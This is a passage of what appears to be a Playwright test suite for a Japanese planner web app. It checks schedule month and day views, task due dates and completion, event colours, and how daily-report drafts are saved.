        stub = """(evs) => { SampleData.eventsOn = (d) => d.getDate() === 9 ? evs.map((e) => ({ ...e, kind: 'event', at: new Date(e.at) })) : [];
          Schedule.refresh(); }"""
        allday = {"at": "2026-11-09T00:00:00", "title": "出張", "allDay": True}
        page.evaluate(stub, [allday])  # 終日だけ
        self.assertEqual(line(), "今日の分はもう過ぎた。先の分を見ておけ。")
        page.evaluate(stub, [allday, {"at": "2026-11-09T15:00:00", "title": "会議", "allDay": False}])  # 時刻のある予定がこの先に
        self.assertEqual(line(), "今日の分はまだ残っている。時間だけ見ておけ。")
        page.evaluate(stub, [allday, {"at": "2026-11-09T09:00:00", "title": "朝会", "allDay": False}])  # 時刻のある予定は過ぎた
        self.assertEqual(line(), "今日の分はもう過ぎた。先の分を見ておけ。")

    def test_task_due_dates_on_schedule(self):
        """タスクの期限を、予定のリストと月表示に出す（D-095）。完了したものも線を引いて残す（D-216）。期限なしは出さない。予定の数や一言には数えない"""
        tasks = [
            {"id": "a", "title": "見積もり", "due": "2026-11-10", "done": False, "createdAt": 1},
            {"id": "b", "title": "済んだ", "due": "2026-11-10", "done": True, "doneAt": 1794182400000, "createdAt": 2},
            {"id": "c", "title": "期限なし", "due": None, "done": False, "createdAt": 3},
            {"id": "d", "title": "請求書", "due": "2026-11-12", "done": False, "createdAt": 4},
        ]
        init = "localStorage.setItem('db.tasks', %s)" % json.dumps(json.dumps(tasks))
        page = self.clock_page(10, 0, "#schedule", init_script=init)
        page.wait_for_selector("#view-schedule", state="visible")
        rows = [r[:2] for r in self.schedule_rows(page, "2026-11-10")]
        self.assertEqual(rows[0], ["タスク", "見積もり"])  # 左の列に「タスク」の札（D-210）
        self.assertEqual([r[1] for r in rows if r[0] == "タスク"], ["見積もり", "済んだ"])
        page.evaluate("""() => { const orig = SampleData.eventsOn;
          SampleData.eventsOn = (d) => d.getDate() === 12 ? [] : orig(d); Schedule.refresh(); }""")
        self.assertEqual([r[:2] for r in self.schedule_rows(page, "2026-11-12")], [["タスク", "請求書"]])  # 予定なしの行は出さない
        # ほかの画面で期限を変えてから開き直すと合う
        page.evaluate("location.hash = '#tasks'")
        page.evaluate("""() => { const l = JSON.parse(localStorage.getItem('db.tasks')); l[0].due = '2026-11-11'; localStorage.setItem('db.tasks', JSON.stringify(l)); }""")
        page.evaluate("location.hash = '#schedule'")
        self.assertEqual(self.schedule_rows(page, "2026-11-11")[0][:2], ["タスク", "見積もり"])
        page.click("#schedule-mode-month")
        cell = self.cal_cell(page, "2026-11-12")
        self.assertIn("請求書", cell["tags"])  # 「□」は押せる四角に見えるので付けない（D-209）
        self.assertIn("タスク1件", page.get_attribute("#cal-grid .cal-cell[data-date='2026-11-12']", "aria-label"))
        page.click("#cal-grid .cal-cell[data-date='2026-11-12']")
        self.assertEqual(page.eval_on_selector_all("#cal-day-list .schedule-row", "els => els.map((e) => e.textContent)"), ["タスク請求書"])

    def test_complete_task_from_schedule(self):
        """予定の画面のタスクの行の四角（D-209）：押すとタスクの画面と同じように完了になり、行とマスの札は線を引いて残る（D-216）。「取り消す」でも、もう一度押しても戻る。月と1日の両方"""
        task = {"id": "t1", "title": "運動（ストレッチ）", "due": "2026-11-09", "done": False, "createdAt": 1, "toReport": True, "subtasks": [{"id": "s1", "title": "準備", "done": False}]}
        seed = "if (!localStorage.getItem('db.tasks')) localStorage.setItem('db.tasks', %s);" % json.dumps(json.dumps([task]))
        stored = lambda page: page.evaluate("(() => { const t = JSON.parse(localStorage.getItem('db.tasks'))[0]; return [t.done, t.subtasks[0].done, !!t.doneAt]; })()")
        for mode, box in (("month", "#cal-day-list"), ("day", "#schedule-days")):
            page = self.clock_page(10, 0, "#schedule", day=9, size=(375, 667), init_script="localStorage.setItem('schedule.view', '%s');" % mode + seed)
            check = page.locator(box + " .task-due .task-done-btn")
            check.scroll_into_view_if_needed()
            b = check.bounding_box()
            self.assertTrue(b["width"] >= 44 and b["height"] >= 44)
            self.assertEqual(page.evaluate("document.documentElement.scrollWidth - innerWidth"), 0)
            page.evaluate("Sound.history.length = 0")
            check.evaluate("(e) => { e.click(); e.click(); }")  # 2度押しても1回だけ
            self.assertEqual(stored(page), [True, True, True])
            self.assertEqual(page.evaluate("Sound.history.filter((s) => s === 'decide').length"), 1)
            self.assertEqual(page.locator(box + " .task-due .task-check").text_content(), "✓")
            struck = """(s) => [...document.querySelectorAll(s)].map((e) => { const c = getComputedStyle(e); return [c.textDecorationLine, c.color]; })"""
            gone = ["line-through", "rgb(173, 191, 179)"]  # --color-text-tertiary
            page.wait_for_function("(s) => document.querySelector(s + ' .task-done-btn').getAttribute('aria-label').endsWith('を未完了に戻す')", arg=box, timeout=3_000)
            tag = "#cal-grid .cal-tag.task"
            self.assertEqual(page.evaluate(struck, box + " .task-due .schedule-title"), [gone])
            self.assertEqual(page.get_attribute(box + " .task-done-btn", "aria-pressed"), "true")
            if mode == "month":
                self.assertEqual(page.evaluate(struck, tag), [gone])
                self.assertIn("予定0件 完了したタスク1件", page.get_attribute("#cal-grid .cal-cell[data-date='2026-11-09']", "aria-label"))
            self.assertIn("「運動（ストレッチ）」を完了にしました", page.text_content("#schedule-toast"))
            page.click("#schedule-toast button")
            self.assertEqual(stored(page), [False, False, False])
            self.assertEqual(page.evaluate(struck, box + " .task-due .schedule-title")[0][0], "none")
            # もう一度押しても未完了に戻る（知らせの帯は出さない）。日報に入れた名前も外れる
            page.locator(box + " .task-due .task-done-btn").click()
            page.wait_for_selector(box + " .task-done-btn[aria-label$='を未完了に戻す']", timeout=3_000)
            self.assertIn("運動（ストレッチ）", page.evaluate("localStorage.getItem('db.reports')"))
            page.locator(box + " .task-due .task-done-btn").click()
            self.assertEqual(stored(page)[0], False)
            self.assertTrue(page.is_hidden("#schedule-toast"))
            self.assertNotIn("運動（ストレッチ）", page.evaluate("localStorage.getItem('db.reports')") or "")
            self.assertEqual(page.locator(box + " .task-due").count(), 1)
            # 保存できなかったら知らせて、行は残す
            page.evaluate("""() => { const orig = Storage.prototype.setItem;
              Storage.prototype.setItem = function (k, v) { if (k === 'db.tasks') throw new Error('QuotaExceededError'); return orig.call(this, k, v); }; }""")
            page.locator(box + " .task-due .task-done-btn").click()
            self.assertIn("保存できませんでした", page.text_content("#schedule-toast"))
            self.assertEqual(stored(page)[0], False)
            self.assertEqual(page.locator(box + " .task-due").count(), 1)

    def test_done_tasks_give_way_in_month_cell(self):
        """月のマス（D-216）：入る数は限られるので、予定・未完了のタスクが先、完了したタスクは下の段。下の一覧の並びは変えない。週次サマリーの詰め込みには数えない"""
        tasks = [{"id": "a", "title": "済み", "due": "2026-11-09", "done": True, "doneAt": 1794182400000, "createdAt": 1, "estimate": 60},
                 {"id": "b", "title": "これから", "due": "2026-11-09", "done": False, "createdAt": 2}]
        event = {"id": "e1", "title": "歯医者", "date": "2026-11-09", "start": "14:00", "end": "15:00", "allDay": False, "memo": ""}
        init = "localStorage.setItem('schedule.view', 'month'); localStorage.setItem('db.tasks', %s); localStorage.setItem('db.events', %s);" % (json.dumps(json.dumps(tasks)), json.dumps(json.dumps([event])))
        page = self.clock_page(10, 0, "#schedule", day=9, init_script=init)
        self.assertEqual(self.cal_cell(page, "2026-11-09")["tags"][:2], ["歯医者", "これから"])
        self.assertEqual(page.eval_on_selector_all("#cal-day-list .task-due .schedule-title", "els => els.map((e) => e.textContent)"), ["済み", "これから"])
        self.assertEqual(page.evaluate("Tasks.onDay('2026-11-09').map((t) => t.title)"), ["これから"])

    def test_task_tag_and_check_shape(self):
        """「タスク」の札は左の列のいつも同じ位置、完了の四角は予定・タスク・ミニタスクで同じ形と大きさ（D-210）。札と四角は縁の色で見分ける"""
        tasks = [{"id": "t1", "title": "運動", "due": "2026-11-09", "done": False, "createdAt": 1, "subtasks": [{"id": "s1", "title": "準備", "done": False}]},
                 {"id": "t2", "title": "コスプレ衣装の布を注文して、届く日も確かめておく", "due": "2026-11-09", "done": False, "createdAt": 2}]
        event = {"id": "e1", "title": "歯医者", "date": "2026-11-09", "start": "14:00", "end": "15:00", "allDay": False, "memo": ""}
        init = "localStorage.setItem('db.tasks', %s); localStorage.setItem('db.events', %s);" % (json.dumps(json.dumps(tasks)), json.dumps(json.dumps([event])))
        line, task_color, green = "rgb(100, 137, 123)", "rgb(150, 152, 75)", "rgb(185, 227, 95)"  # --color-line・--ring-c6・--color-success
        shape = "els => els.map((e) => { const c = getComputedStyle(e), r = e.getBoundingClientRect(); return [r.width, r.height, c.backgroundColor, c.clipPath !== 'none', c.borderTopWidth]; })"
        for mode, box in (("month", "#cal-day-list"), ("day", "#schedule-days")):
            page = self.clock_page(10, 0, "#schedule", day=9, size=(375, 667), init_script="localStorage.setItem('schedule.view', '%s');" % mode + init)
            tags = page.eval_on_selector_all(box + " .task-tag", """els => els.map((e) => { const r = e.getBoundingClientRect(), row = e.closest('li').getBoundingClientRect();
              return [Math.round(r.left - row.left), r.height, getComputedStyle(e).backgroundColor, Math.abs((r.top + r.bottom) / 2 - (row.top + row.bottom) / 2) <= 1]; })""")
            self.assertEqual(len(tags), 2)
            self.assertEqual(tags[0], tags[1])  # 名前の長さで動かない
            self.assertEqual(tags[0][1:], [19, task_color, True])
            lefts = page.eval_on_selector_all(box + " .schedule-row:not(.routine-row-item) .schedule-title", "els => els.map((e) => Math.round(e.getBoundingClientRect().left))")
            self.assertEqual(len(set(lefts)), 1)  # 名前の頭は、予定の行ともそろう
            self.assertEqual(page.eval_on_selector_all(box + " .task-check", shape), [[18, 18, line, True, "0px"]] * 2)
            # 左の色の線は、色を選べる予定の行だけ。タスクの行には付けない（D-211）
            bars = "els => els.map((e) => getComputedStyle(e, '::before').content !== 'none')"
            self.assertEqual(page.eval_on_selector_all(box + " .task-due", bars), [False, False])
            events = page.eval_on_selector_all(box + " .event-row", bars)
            self.assertTrue(events)
            self.assertEqual(set(events), {mode == "month"})
            # 設定でタスクの色を変えたら、マスの札と一覧の札の縁が同じ色で付いていく
            page.evaluate("() => { RingColors.set('task', 'c8'); Schedule.refresh(); }")
            hue = page.eval_on_selector(box + " .task-tag", "e => getComputedStyle(e).backgroundColor")
            self.assertNotEqual(hue, task_color)
            if mode == "month":
                self.assertEqual(page.eval_on_selector_all("#cal-grid .cal-tag.task", "els => els.map((e) => getComputedStyle(e).backgroundColor)")[0], hue)
            self.assertEqual(page.evaluate("document.documentElement.scrollWidth - innerWidth"), 0)
        page = self.tasks_page(tasks=tasks)
        page.click("#task-list .task-item[data-id=t1] .sub-bar")
        self.assertEqual(page.eval_on_selector_all("#task-list .task-check", shape), [[18, 18, line, True, "0px"]] * 3)
        page.click("#task-list .task-item[data-id=t2] .task-done-btn")
        self.assertEqual(page.eval_on_selector("#task-list .task-item[data-id=t2] .task-check", "e => getComputedStyle(e).backgroundColor"), green)

    def cal_cell(self, page, date):
        return page.eval_on_selector(f"#cal-grid .cal-cell[data-date='{date}']", """e => ({
          date: e.querySelector('.cal-date').textContent, tags: [...e.querySelectorAll('.cal-tag')].map(t => t.textContent),
          more: e.querySelector('.cal-more') ? e.querySelector('.cal-more').textContent : null,
          out: e.classList.contains('out'), today: e.classList.contains('today'),
          pressed: e.getAttribute('aria-pressed'), label: e.getAttribute('aria-label') })""")

    def test_schedule_switch_to_month_and_remember(self):
        page = self.schedule_page()
        self.assertEqual(page.get_attribute("#schedule-mode-day", "aria-pressed"), "true")
        page.click("#schedule-mode-month")
        self.assertTrue(page.is_visible("#schedule-month-view"))
        self.assertTrue(page.is_hidden("#schedule-day-view"))
        self.assertEqual(page.get_attribute("#schedule-mode-month", "aria-pressed"), "true")
        self.assertEqual(page.get_attribute("#schedule-mode-day", "aria-pressed"), "false")
        page.reload()  # 選んだ表示を覚えている
        page.wait_for_selector("#schedule-month-view", state="visible", timeout=3_000)
        page.click("#schedule-mode-day")
        self.assertTrue(page.is_visible("#schedule-day-view"))
        self.assertEqual(page.evaluate("localStorage.getItem('schedule.view')"), "day")
        # 前に「リスト」を選んでいた人は「1日」（D-109）
        page.evaluate("localStorage.setItem('schedule.view', 'list')")
        page.reload()
        page.wait_for_selector("#schedule-day-view", state="visible", timeout=3_000)
    def test_month_grid_dates_tags_and_today(self):
        page = self.schedule_page(mode="month", events=TEST_EVENTS)
        self.assertEqual(page.text_content("#cal-title"), "2026年11月")
        dates = page.eval_on_selector_all("#cal-grid .cal-cell", "els => els.map(e => e.dataset.date)")
        self.assertEqual(len(dates), 35)  # 2026年11月は日曜はじまりで5週
        self.assertEqual([dates[0], dates[-1]], ["2026-11-01", "2026-12-05"])
        self.assertEqual(page.text_content(".cal-week"), "日月火水木金土")
        today = self.cal_cell(page, "2026-11-09")
        self.assertEqual([today["today"], today["pressed"], today["tags"]], [True, "true", []])  # 生活の時刻はタグにしない
        self.assertTrue(today["label"].startswith("今日 11月9日(月)"))
        self.assertEqual(len(page.query_selector_all("#cal-grid .cal-cell.today")), 1)
        sat = self.cal_cell(page, "2026-11-14")
        self.assertEqual([sat["date"], sat["tags"], sat["more"]], ["14", ["部屋の片づけ", "買い出し"], "+1"])
        self.assertEqual(sat["label"], "11月14日(土) 予定3件")
        self.assertEqual(self.cal_cell(page, "2026-11-20")["tags"], ["旅行"])
        self.assertEqual(self.cal_cell(page, "2026-11-21")["tags"], [])  # 続く終日の予定は1本の帯。名前は始まりの日だけ（D-203）
        self.assertEqual(self.cal_cell(page, "2026-11-21")["label"], "11月21日(土) 予定1件")  # 件数の読み上げは日ごと
        dec = self.cal_cell(page, "2026-12-03")
        self.assertEqual([dec["out"], dec["tags"]], [True, ["読書会"]])
        # 今日には予定がないので、下は「予定なし」
        self.assertEqual(page.text_content("#cal-day-title"), "11月9日(月)")
        self.assertEqual(page.text_content("#cal-day-list"), "予定なし")

    def test_month_tap_day_shows_that_days_events(self):
        page = self.schedule_page(mode="month", events=TEST_EVENTS)
        page.click("#cal-grid .cal-cell[data-date='2026-11-14']")
        self.assertEqual(self.cal_cell(page, "2026-11-14")["pressed"], "true")
        self.assertEqual(self.cal_cell(page, "2026-11-09")["pressed"], "false")
        self.assertEqual(page.text_content("#cal-day-title"), "11月14日(土)")
        rows = [r[:2] for r in page.eval_on_selector_all("#cal-day-list .schedule-row", self.ROWS)]
        self.assertEqual(rows, [["終日", "部屋の片づけ"], ["10:00", "買い出し"], ["19:00", "友人と夕食"]])
        # 月の外の日を押すと、その月に移る
        page.click("#cal-grid .cal-cell[data-date='2026-12-03']")
        self.assertEqual(page.text_content("#cal-title"), "2026年12月")
        self.assertEqual(page.text_content("#cal-day-title"), "12月3日(木)")

    BANDS = """() => [...document.querySelectorAll('#cal-grid .cal-tag')].map((t) => { const r = t.getBoundingClientRect(), c = t.closest('.cal-cell');
      const cells = [...document.querySelectorAll('#cal-grid .cal-cell')].filter((x) => { const q = x.getBoundingClientRect(); return q.top <= r.top && r.top < q.bottom && r.left < q.right - 4 && r.right > q.left + 4; });
      return [t.textContent, cells.map((x) => x.dataset.date.slice(5)), t.className.replace('cal-tag hue ', ''), [...c.children].indexOf(t)]; })"""

    def test_month_joins_same_allday_events(self):
        """同じ名前の終日の予定が続く日は1本の帯にし、名前は始まりの日だけ（D-203）。1つの予定の期間も、別々に入れた予定もつなぐ。
        週をまたいだら次の週の頭にもう一度名前。時刻のある予定・間のあいた日・色の違う予定はつながない。3つめからは「+n」"""
        events = [_ev(1, "2026-11-12", "CW"), _ev(2, "2026-11-13", "CW"), _ev(3, "2026-11-12", "通院", "10:00", "11:00"), _ev(4, "2026-11-13", "通院", "10:00", "11:00"),
                  _ev(5, "2026-11-20", "旅行", end_date="2026-11-23"), _ev(6, "2026-11-25", "CW"), {**_ev(7, "2026-11-26", "CW"), "color": "c2"},
                  _ev(8, "2026-11-03", "当番"), _ev(9, "2026-11-05", "当番"), _ev(10, "2026-11-13", "電話", "18:00", "18:30")]
        for size in ((393, 852), (375, 667)):
            page = self.schedule_page(mode="month", events=events, size=size)
            self.assertEqual(page.evaluate(self.BANDS), [
                ["当番", ["11-03"], "c5", 1], ["当番", ["11-05"], "c5", 1],
                ["CW", ["11-12", "11-13"], "c5", 1], ["通院", ["11-12"], "c5", 2], ["通院", ["11-13"], "c5", 2],
                ["旅行", ["11-20", "11-21"], "c5 after", 1], ["旅行", ["11-22", "11-23"], "c5 before", 1],
                ["CW", ["11-25"], "c5", 1], ["CW", ["11-26"], "c2", 1]])
            self.assertEqual(self.cal_cell(page, "2026-11-13")["more"], "+1")
            self.assertEqual(page.evaluate("document.documentElement.scrollWidth - innerWidth"), 0)
            tops = page.eval_on_selector_all("#cal-grid .cal-cell", "els => els.map((e) => e.children[1].getBoundingClientRect().top - e.getBoundingClientRect().top)")
            self.assertEqual(len(set(tops)), 1)  # 1段目の高さは、どの日もそろう
        # 帯は1日の輪の札と同じ高さ・札の色（白い文字）。続く日の上の帯を押しても、その日が選ばれる
        style = page.eval_on_selector("#cal-grid .cal-tag.c2", "e => { const s = getComputedStyle(e); return [s.borderTopLeftRadius, s.height, s.backgroundColor, s.color]; }")
        self.assertEqual(style, ["0px", "17px", "rgb(25, 113, 98)", "rgb(244, 241, 232)"])
        r = page.eval_on_selector("#cal-grid .cal-tag.c5", "e => { e.scrollIntoView({ block: 'center' }); const b = [...document.querySelectorAll('#cal-grid .cal-tag')].find((t) => t.textContent === 'CW').getBoundingClientRect(); return [b.right - 10, b.top + 8]; }")
        page.mouse.click(*r)
        self.assertEqual(page.text_content("#cal-day-title"), "11月13日(金)")
        # 続く終日の予定の行には期間を添える
        page.click("#cal-grid .cal-cell[data-date='2026-11-21']")
        self.assertEqual(page.text_content("#cal-day-list .event-sub"), "11/20(金)〜11/23(月)")

    def test_month_shapes(self):
        """月の形（D-204）：角丸は使わない。帯は始まりの左上と終わりの右下だけ斜めに落とし、週をまたぐ側は落とさない。
        選んだ日は斜めの角の白い線、今日は数字の下の金の線で、同じ日でも両方が見える"""
        page = self.schedule_page(mode="month", events=[_ev(1, "2026-11-20", "旅行", end_date="2026-11-23"), _ev(2, "2026-11-25", "CW")])
        page.click("#cal-grid .cal-cell.today")
        rounded = page.evaluate("""() => [...document.querySelectorAll('#cal-grid, #cal-grid *, .cal-day')].flatMap((e) => [null, '::before', '::after']
          .map((p) => getComputedStyle(e, p).borderTopLeftRadius)).filter((r) => r !== '0px')""")
        self.assertEqual(rounded, [])
        cuts = page.eval_on_selector_all("#cal-grid .cal-tag", "els => els.map((e) => { const s = getComputedStyle(e); return [s.getPropertyValue('--cut-start').trim(), s.getPropertyValue('--cut-end').trim()]; })")
        self.assertEqual(cuts, [["4px", "0%"], ["0%", "4px"], ["4px", "4px"]])
        marks = page.evaluate("""() => { const c = document.querySelector('#cal-grid .cal-cell.today'), s = getComputedStyle(c, '::before'), d = getComputedStyle(c.querySelector('.cal-date'), '::after');
          return [c.getAttribute('aria-pressed'), s.clipPath.startsWith('polygon'), s.backgroundColor, d.backgroundColor, d.height]; }""")
        self.assertEqual(marks, ["true", True, "rgb(244, 241, 232)", "rgb(232, 196, 92)", "2px"])
        self.assertTrue(page.eval_on_selector(".cal-day", "e => getComputedStyle(e).clipPath").startswith("polygon"))

    def test_month_day_panel_and_dayoff(self):
        """選んだ日の面（D-203）：日付と「平日・休日」が1行に並び、すぐ下に予定。1日の帯や「この日に予定を足す」は置かない（足すのは上の＋）。休日のマスは薄い面"""
        for size in ((393, 852), (375, 667)):
            page = self.schedule_page(mode="month", events=TEST_EVENTS, size=size)
            page.click("#cal-grid .cal-cell[data-date='2026-11-12']")
            box = page.evaluate("""() => { const r = (s) => { const b = document.querySelector(s).getBoundingClientRect(); return { x: b.left, y: b.top, r: b.right, b: b.bottom }; };
              return { h: r('#cal-day-title'), t: r('#cal-daytype'), l: r('#cal-day-list'), p: r('.cal-day') }; }""")
            self.assertLess(box["h"]["r"], box["t"]["x"])
            self.assertTrue(box["t"]["y"] < (box["h"]["y"] + box["h"]["b"]) / 2 < box["t"]["b"])
            self.assertLessEqual(box["l"]["y"] - box["t"]["b"], 8)  # いつもどおりの日は、間に空きを作らない
            self.assertLessEqual(box["t"]["r"], box["p"]["r"] - 12)
            self.assertEqual(page.eval_on_selector_all("#cal-daytype button", "els => els.filter((e) => { const r = e.getBoundingClientRect(); return r.width < 44 || r.height < 44; }).length"), 0)
            self.assertEqual(page.query_selector_all("#schedule-month-view .add-slot, #schedule-month-view .strip-bar"), [])
        off = page.eval_on_selector_all("#cal-grid .cal-cell.off", "els => els.map((e) => e.dataset.date.slice(5))")
        self.assertEqual(off[:4], ["11-01", "11-03", "11-07", "11-08"])  # 日曜・祝日（文化の日）・土曜
        self.assertIn("11-23", off)  # 勤労感謝の日
        self.assertNotIn("11-12", off)
        page.click("#cal-daytype [data-daytype=holiday]")
        self.assertIn("off", page.get_attribute("#cal-grid .cal-cell[data-date='2026-11-12']", "class").split())

    def test_event_color(self):
        """予定ごとの色（D-203）：8色から選ぶ。選ばなければ設定の「予定」の色（null のまま）。月・1日の輪・ホームの次の予定で同じ色。
        くり返しは先の回も同じ色。輪の上で動かしても色は変わらない"""
        page = self.schedule_page(hour=10, mode="month")
        page.click("#event-add-open")
        self.assertEqual(page.text_content("#event-color-now"), "金")
        self.assertEqual(page.eval_on_selector_all("#event-colors button", "els => els.map((e) => [e.getAttribute('aria-label'), e.getAttribute('aria-pressed')])")[4], ["金", "true"])
        page.fill("#event-title", "金のまま")
        page.fill("#event-start", "20:00")
        page.click("#event-save")
        page.wait_for_selector("#event-sheet", state="hidden", timeout=3_000)
        page.click("#event-add-open")
        page.fill("#event-title", "歯医者")
        page.fill("#event-start", "12:00")
        page.click("#event-colors [aria-label=空色]")
        self.assertEqual(page.text_content("#event-color-now"), "空色")
        page.click("#event-save")
        page.wait_for_selector("#event-sheet", state="hidden", timeout=3_000)
        self.assertEqual([(e["title"], e["color"]) for e in self.stored_events(page)], [("金のまま", None), ("歯医者", "c8")])
        self.assertEqual(page.eval_on_selector_all("#cal-grid .cal-tag", "els => els.map((e) => [e.textContent, e.className])"), [["歯医者", "cal-tag hue c8"], ["金のまま", "cal-tag hue c5"]])
        self.assertEqual(page.eval_on_selector_all("#cal-day-list .schedule-row", "els => els.map((e) => ['c5', 'c8'].find((c) => e.classList.contains(c)))"), ["c8", "c5"])
        page.click("#schedule-mode-day")
        self.assertEqual(page.eval_on_selector_all("#day-ring .ring-seg.event", "els => els.map((e) => e.getAttribute('class'))"), ["ring-seg event c8", "ring-seg event c5"])
        # 輪の上で動かすときの直し方（色を渡さなくても）で、色は残る
        page.evaluate("() => { const e = Calendar.load().find((x) => x.title === '歯医者'); Calendar.update(e.id, { title: e.title, memo: e.memo, allDay: false, date: e.date, start: '12:30', end: '13:30', repeat: [] }); }")
        self.assertEqual([(e["start"], e["color"]) for e in self.stored_events(page) if e["title"] == "歯医者"], [("12:30", "c8")])
        page.evaluate("location.hash = '#home'")
        page.clock.run_for(1000)
        self.assertEqual(page.evaluate("beadsFor({ kind: 'event', at: new Date(Date.now() + 9e5), ref: { color: 'c8' } }, new Date()).color"), "c8")
        self.assertEqual(page.evaluate("beadsFor({ kind: 'event', at: new Date(Date.now() + 9e5), ref: { color: null } }, new Date()).color"), "c5")
        # くり返し：先の回も同じ色。この回だけ直すと、その回だけ変わる
        page.evaluate("Calendar.add({ title: '英会話', memo: '', color: 'c7', allDay: false, date: '2026-11-11', start: '18:00', end: '19:00', repeat: [3] })")
        self.assertEqual({e["color"] for e in self.stored_events(page) if e["title"] == "英会話"}, {"c7"})
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.eventSeries')"))[0]["color"], "c7")
        page.evaluate("() => { const e = Calendar.load().find((x) => x.title === '英会話'); Calendar.update(e.id, { ...e, color: 'c1', repeat: [3] }, 'one'); }")
        self.assertEqual([e["color"] for e in self.stored_events(page) if e["title"] == "英会話"][:2], ["c1", "c7"])
        # 形の違う色は読まない。設定の「予定」の色を変えると、選んでいない予定が付いていく
        page.evaluate("() => { const l = JSON.parse(localStorage.getItem('db.events')); l[0].color = 'red;'; localStorage.setItem('db.events', JSON.stringify(l)); RingColors.set('event', 'c3'); }")
        self.assertEqual(page.evaluate("Calendar.load()[0].color"), None)
        self.assertEqual(page.evaluate("RingColors.ofEvent(Calendar.load()[0])"), "c3")

    def test_month_prev_next_and_today(self):
        page = self.schedule_page(mode="month")
        page.click("#cal-next")
        self.assertEqual(page.text_content("#cal-title"), "2026年12月")
        self.assertEqual(page.text_content("#cal-day-title"), "12月1日(火)")
        self.assertEqual(len(page.query_selector_all("#cal-grid .cal-cell.today")), 0)
        page.click("#cal-next")
        self.assertEqual(page.text_content("#cal-title"), "2027年1月")  # 年をまたぐ
        self.assertEqual(len(page.query_selector_all("#cal-grid .cal-cell")), 42)  # 2027年1月は金曜はじまりで6週
        page.click("#cal-today")
        self.assertEqual(page.text_content("#cal-title"), "2026年11月")
        self.assertEqual(self.cal_cell(page, "2026-11-09")["pressed"], "true")
        page.click("#cal-prev")
        self.assertEqual(page.text_content("#cal-title"), "2026年10月")

    def test_schedule_screen_no_gold_fill_sizes_and_width(self):
        gold = """() => [...document.querySelectorAll('#view-schedule *')]
          .filter((e) => e.getClientRects().length && getComputedStyle(e).backgroundColor === 'rgb(232, 196, 92)')
          .map((e) => e.id || e.className)"""
        page = self.schedule_page(size=(375, 667))
        self.assertEqual(page.evaluate(gold), [])  # 見るだけの画面なので金の塗りはない
        heights = page.eval_on_selector_all("#schedule-days .schedule-row", "els => els.map(e => e.getBoundingClientRect().height)")
        self.assertTrue(all(h >= 52 for h in heights), heights)
        self.assertLessEqual(page.evaluate("document.documentElement.scrollWidth"), 375)
        self.assertEqual(page.eval_on_selector(".schedule-time", "e => getComputedStyle(e).fontVariantNumeric"), "tabular-nums")
        self.assertGreaterEqual(page.eval_on_selector("#schedule-mode-month", "e => e.getBoundingClientRect().height"), 44)
        page.click("#schedule-mode-month")
        self.assertEqual(page.evaluate(gold), [])
        self.assertLessEqual(page.evaluate("document.documentElement.scrollWidth"), 375)
        boxes = page.eval_on_selector_all("#cal-grid .cal-cell", "els => els.map(e => { const r = e.getBoundingClientRect(); return [r.width, r.height]; })")
        self.assertTrue(all(w >= 44 and h >= 44 for w, h in boxes), boxes[:3])  # マスは押せる大きさ
        self.assertEqual(len({round(w) for w, _ in boxes}), 1)  # 7列が同じ幅（長いタグで広がらない）
        for sel in ("#cal-prev", "#cal-next", "#cal-today"):
            r = page.eval_on_selector(sel, "e => { const r = e.getBoundingClientRect(); return [r.width, r.height]; }")
            self.assertTrue(r[0] >= 44 and r[1] >= 44, (sel, r))

    # ---------- レビューで見つけた点の修正（D-033, D-034） ----------
    CORS = {"Access-Control-Allow-Origin": "*", "Access-Control-Allow-Headers": "Authorization, Content-Type",
            "Access-Control-Allow-Methods": "GET, POST, OPTIONS"}

    def worker_handler(self, calls, respond):
        """respond(path, method) が (status, body) を返す。None なら通信の失敗。"""
        def handler(route):
            req = route.request
            if req.method == "OPTIONS":
                route.fulfill(status=204, headers=self.CORS)
                return
            path = req.url.split("/api/", 1)[1]
            calls.append(path)
            r = respond(path, req.method)
            if r is None:
                route.abort()
            else:
                route.fulfill(status=r[0], content_type="application/json", headers=self.CORS, body=json.dumps(r[1]))
        return handler

    def test_tasks_due_today_lasts_until_4am(self):
        tasks = [{"id": "a", "title": "昨日の暦で今日まで", "due": "2026-11-09", "done": False, "createdAt": 1}]
        page = self.tasks_page(hour=1, minute=30, day=10, tasks=tasks)
        self.assertIn("今日まで", page.text_content("#task-list li[data-id=a]"))
        page.click(ADD_NONE)
        page.click("#task-form .chip[data-due=today]")
        self.assertEqual(page.input_value("#task-due"), "2026-11-09")
        page = self.tasks_page(hour=4, minute=0, day=10, tasks=tasks)
        self.assertIn("期限切れ", page.text_content("#task-list li[data-id=a]"))

    def test_report_draft_survives_reload(self):
        page = self.report_page()
        page.fill("#report-log", "書いている途中")
        page.click("#report-form .mood[data-mood=tired]")
        page.reload()  # iPhone が裏でアプリを終了したのと同じ
        page.wait_for_function("dialogue !== null")
        self.assertEqual(page.input_value("#report-log"), "書いている途中")
        self.assertEqual(page.get_attribute("#report-form .mood[data-mood=tired]", "aria-pressed"), "true")
        self.assertIn("書きかけ", page.text_content("#report-status"))
        self.assertIsNone(page.evaluate("localStorage.getItem('db.reports')"))  # まだ日報としては保存していない
        page.click("#report-save")
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.reports')"))["2026-11-09"]["log"], "書いている途中")
        self.assertIsNone(page.evaluate("localStorage.getItem('db.reportDraft')"))
        page.reload()
        page.wait_for_function("dialogue !== null")
        self.assertIn("保存済み", page.text_content("#report-status"))

    def test_report_saves_under_shown_date_across_4am(self):
        page = self.report_page(hour=3, minute=50, day=10)
        self.assertEqual(page.text_content("#report-date"), "11月9日(月)")
        page.fill("#report-log", "深夜に書いた")
        page.clock.fast_forward(15 * 60_000)  # 4:05。画面は開いたまま
        page.click("#report-save")
        self.assertEqual(list(json.loads(page.evaluate("localStorage.getItem('db.reports')"))), ["2026-11-09"])

    def test_report_old_draft_is_kept_as_that_days_report(self):
        page = self.report_page(hour=3, minute=50, day=10)
        page.fill("#report-log", "保存し忘れ")
        self.hide_and_return(page, 15 * 60_000)  # 4:05 に戻る
        self.assertEqual(page.text_content("#report-date"), "11月10日(火)")
        self.assertEqual(page.input_value("#report-log"), "")
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.reports')"))["2026-11-09"]["log"], "保存し忘れ")
        self.assertIn("保存し忘れ", page.text_content("#report-list"))

    def test_notification_params_are_removed_from_url(self):
        page = self.clock_page(12, 0, "&source=webpush&trigger=midday_check.meal_overdue&line=0#timer")
        self.assertEqual(page.text_content("#bubble-text"), "そろそろ飯の時間、過ぎてるぞ。食べたら開いて押しておけ。")
